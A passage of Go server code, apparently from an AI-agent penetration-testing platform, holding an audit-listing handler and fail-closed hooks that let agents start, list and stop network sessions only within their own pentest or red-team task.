	if raw := strings.TrimSpace(r.URL.Query().Get("limit")); raw != "" {
		v, err := strconv.Atoi(raw)
		if err != nil || v <= 0 || v > 500 {
			writeErr(w, http.StatusBadRequest, "limit must be between 1 and 500")
			return
		}
		limit = v
	}
	entries, err := s.m.pg.ListNetworkSessionAudit(task.ID, sessionID, limit)
	if err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"task_id": task.ID, "audit": entries, "count": len(entries)})
}

// --- agent hook wiring (fail-closed cross-task checks) ---

func networkSessionRunTask(ctx context.Context, expectedTaskID int64, tool string) (int64, error) {
	ri := agent.RunInfoFrom(ctx)
	if ri.TaskID <= 0 || (expectedTaskID > 0 && ri.TaskID != expectedTaskID) {
		return 0, errors.New(tool + ": cross-task or missing run context (fail-closed)")
	}
	if ri.EngagementMode != db.EngagementModePentest && ri.EngagementMode != db.EngagementModeRedteam {
		return 0, errors.New(tool + ": only available in pentest/redteam runs (fail-closed)")
	}
	return ri.TaskID, nil
}

func (s *Server) agentNetworkSessionStartHook(ctx context.Context, req agent.NetworkSessionStartRequest) (map[string]any, error) {
	taskID, err := networkSessionRunTask(ctx, req.TaskID, "network_session_start")
	if err != nil {
		return nil, err
	}
	task, err := s.m.pg.GetTask(taskID)
	if err != nil || task == nil {
		return nil, errors.New("task not found")
	}
	row, err := s.startNetworkSessionInternal(ctx, task, networkSessionRequest{
		Kind: req.Kind, Tool: req.Tool, TargetHost: req.TargetHost,
		TargetPort: req.TargetPort, LocalPort: req.LocalPort, TTLSeconds: req.TTLSeconds,
	}, "agent")
	if err != nil {
		return nil, err
	}
	return networkSessionToMap(row), nil
}

func (s *Server) agentNetworkSessionListHook(ctx context.Context, req agent.NetworkSessionStartRequest) ([]map[string]any, error) {
	taskID, err := networkSessionRunTask(ctx, req.TaskID, "network_session_list")
	if err != nil {
		return nil, err
	}
	s.reconcileRunnerNetworkSessions(ctx, taskID)
	rows, lerr := s.m.pg.ListNetworkSessions(taskID, false, 50)
	if lerr != nil {
		return nil, lerr
	}
	out := make([]map[string]any, 0, len(rows))
	for _, row := range rows {
		if m := networkSessionToMap(row); m != nil {
			out = append(out, m)
		}
	}
	return out, nil
}

func (s *Server) agentNetworkSessionStopHook(ctx context.Context, req agent.NetworkSessionStartRequest, sessionID int64) (map[string]any, error) {
	taskID, err := networkSessionRunTask(ctx, req.TaskID, "network_session_stop")
	if err != nil {
		return nil, err
	}
	row, serr := s.stopNetworkSessionInternal(ctx, taskID, sessionID, "agent")
	if serr != nil {
		return nil, serr
	}
	return networkSessionToMap(row), nil
}
